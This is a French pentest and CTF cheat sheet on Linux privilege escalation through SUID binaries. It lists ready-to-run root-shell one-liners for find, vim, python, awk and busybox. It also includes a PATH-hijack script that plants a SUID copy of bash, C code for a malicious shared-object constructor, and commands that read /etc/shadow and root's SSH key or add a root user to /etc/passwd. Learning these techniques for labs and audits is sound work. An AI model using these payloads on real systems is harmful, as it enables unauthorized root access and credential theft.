# SUID (Set-User-ID) — Linux PrivEsc

> Un binaire SUID s'exécute avec les privilèges de son **propriétaire** (souvent `root`), pas de l'utilisateur qui le lance. C'est un vecteur classique en CTF/pentest.

## 1. Énumération

```bash
# Trouver les SUID root/usérisés
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
find / -uid 0 -perm -4000 -type f 2>/dev/null

# Avec détails
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null

# Comparer à une baseline système (ce qui sort de l'ordinaire est intéressant)
```

SUID "normaux" (souvent légitimes) : `passwd`, `sudo`, `su`, `mount`, `umount`, `pkexec`, `newgrp`, `chsh`, `chfn`.  
SUID intéressants : `find`, `vim`, `nmap`, `python`, `bash`, `cp`, `tar`, `less`, `env`, `busybox`, binaires custom dans `/opt`, `/usr/local/bin`, `/home`.

## 2. Schéma

```
Binaire SUID (owner root, mode -rwsr-xr-x)
        │
        ├─ Binaire standard connu ─────────> GTFOBins (+suid) => shell/read/write
        ├─ Binaire custom/inconnu ─────────> strings/ltrace/strace
        │      ├─ appelle commande sans chemin absolu ("cp") -> PATH hijack
        │      ├─ charge .so depuis chemin writable ─────────> shared object hijack
        │      ├─ lit/écrit fichier contrôlable ─────────────> abuse logique
        │      └─ bug mémoire (BOF) ─────────────────────────> exploit binaire
        └─ Binaire connu mais vulnérable ──> CVE (pkexec, etc.)
```

## 3. Cas A — SUID GTFOBins (standard)

Référence : https://gtfobins.github.io/#+suid

### Exemples réels / payloads

```bash
# find
find . -exec /bin/sh -p \; -quit

# vim / view
vim -c ':py3 import os; os.execl("/bin/sh","sh","-pc","reset; exec sh -p")'
# ou plus simple si shell intégré
vim -c ':!/bin/sh -p'

# bash (si SUID, rare mais vu en labs)
./bash -p

# python/perl/ruby/node
python3 -c 'import os; os.execl("/bin/sh","sh","-p")'
perl -e 'exec "/bin/sh";'
ruby -e 'exec "/bin/sh"'
node -e 'require("child_process").spawn("/bin/sh",["-p"],{stdio:[0,1,2]})'

# less / more / man
less /etc/hosts
!/bin/sh -p

# cp (écriture arbitraire -> /etc/passwd)
# Lire shadow si SUID + lecture
# cas classique: cp permet d'écraser des fichiers
openssl passwd -1 -salt pwn pwned123
# créer un passwd modifié puis le copier par-dessus
cp /tmp/passwd /etc/passwd

# base64 (lecture arbitraire)
base64 /etc/shadow | base64 -d
base64 /root/.ssh/id_rsa | base64 -d

# busybox
busybox sh -p

# env
env /bin/sh -p

# awk
awk 'BEGIN {system("/bin/sh -p")}'
```

**Important :** utiliser `-p` avec `sh/bash` pour préserver l'effective UID. Sans ça, bash peut drop les privilèges.

## 4. Cas B — SUID custom : PATH hijack (commande relative)

### Exemple réel (très fréquent HTB/THM/PG)

```bash
$ ls -la /usr/local/bin/backup
-rwsr-xr-x 1 root root 16784 Apr 10  /usr/local/bin/backup

$ strings /usr/local/bin/backup
...
system("tar -czf /tmp/backup.tar.gz /var/www/html")
...
```

Le binaire appelle `tar` **sans chemin absolu** (`/bin/tar`). Le shell résout via `$PATH`.

### Exploitation
```bash
cd /tmp
cat > tar << 'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
SH
chmod +x tar
export PATH=/tmp:$PATH
/usr/local/bin/backup
ls -la /tmp/rootbash
/tmp/rootbash -p
```

### Variante : appel à `service`, `ps`, `date`, `curl` etc.
Même principe : créer un faux binaire du même nom dans un dossier que tu contrôles, mettre ce dossier en premier dans `PATH`.

```bash
strings /usr/local/bin/statuscheck
# "service apache2 status"  -> hijack "service"
```

## 5. Cas C — SUID custom : shared object (.so) hijack

### Détection
```bash
strace /usr/local/bin/suidprog 2>&1 | grep -iE "open|access|no such file"
ltrace /usr/local/bin/suidprog 2>&1 | head
ldd /usr/local/bin/suidprog
```

Exemple de signal :
```
openat(AT_FDCWD, "/usr/lib/libcustom.so", O_RDONLY) = -1 ENOENT
# ou un dossier writable dans RPATH/RUNPATH
```

### Exploitation
```c
// /tmp/libcustom.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

static void inject() __attribute__((constructor));
void inject() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
```
```bash
gcc -shared -fPIC -o /path/writable/libcustom.so /tmp/libcustom.c
/usr/local/bin/suidprog
```

### RPATH/RUNPATH writable
```bash
readelf -d /usr/local/bin/suidprog | grep -E "RPATH|RUNPATH"
# Si RPATH pointe vers un dossier writable par toi -> y déposer une .so malveillante
```

## 6. Cas D — SUID + lecture/écriture arbitraire

Certains SUID ne donnent pas un shell mais permettent d'abuser d'un fichier sensible.

### Lecture arbitraire
```bash
# base64 SUID
base64 /etc/shadow | base64 -d
base64 /root/root.txt | base64 -d

# cp SUID: copier shadow vers /tmp puis lire
cp /etc/shadow /tmp/shadow && cat /tmp/shadow
```

### Écriture arbitraire
```bash
# cp SUID: écraser /etc/passwd avec une version modifiée
# tee-like via SUID editor: insérer un user root
# nano/vim SUID: éditer /etc/passwd directement
```

Ajouter un user root dans `/etc/passwd` :
```bash
openssl passwd -1 -salt x password123
# -> $1$x$...
# ajouter la ligne:
# hacker:$1$x$A9...:0:0:root:/root:/bin/bash
su hacker
```

## 7. Cas E — SUID sur des interpréteurs/bins "surprenants"

Toujours vérifier GTFOBins, même pour des binaires qui semblent anodins :
- `aria2c`, `curl`, `wget` (upload/download/overwrite)
- `docker` (si SUID, rare) / `taskset` / `time` / `timeout`
- `xxd` (lecture/écriture)
- `openssl` (lecture fichiers)

Exemple :
```bash
# openssl SUID pour lire un fichier
openssl enc -in /etc/shadow -out /tmp/shadow.enc
openssl enc -d -in /tmp/shadow.enc -out /tmp/shadow.txt
cat /tmp/shadow.txt
```

## 8. Analyse d'un binaire custom (workflow)

```bash
file /usr/local/bin/weird
ls -la /usr/local/bin/weird
strings -n 6 /usr/local/bin/weird
ltrace /usr/local/bin/weird
strace -f /usr/local/bin/weird
objdump -R /usr/local/bin/weird   # si dispo
```

Indicateurs à chercher :
- `system("...")` avec commande non absolue
- `fopen("/tmp/...", ...)` sur un chemin prévisible
- `asprintf`/concat d'arguments sans validation
- chargement de config depuis un chemin writable

## 9. Cas réel de référence

- **HTB Lame** (legacy) : `nmap` SUID ancien en mode interactif `!sh` (pédagogique).
- **HTB/THM multiples** : SUID custom appelant `cp`/`tar`/`ps` sans chemin absolu.
- **THM Linux PrivEsc** : exercices dédiés SUID (base64, find, etc.).

## 10. Checklist

```text
[ ] find / -perm -4000 -type f 2>/dev/null
[ ] Comparer avec GTFOBins (+suid)
[ ] Identifier les binaires non-standards
[ ] strings/ltrace/strace sur les custom
[ ] Commandes relatives ? (PATH hijack)
[ ] .so manquantes / RPATH writable ? (SO hijack)
[ ] Le binaire permet-il read/write arbitraire ?
[ ] Toujours tester avec /bin/sh -p
```

## Références
- https://gtfobins.github.io/#+suid
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#suid
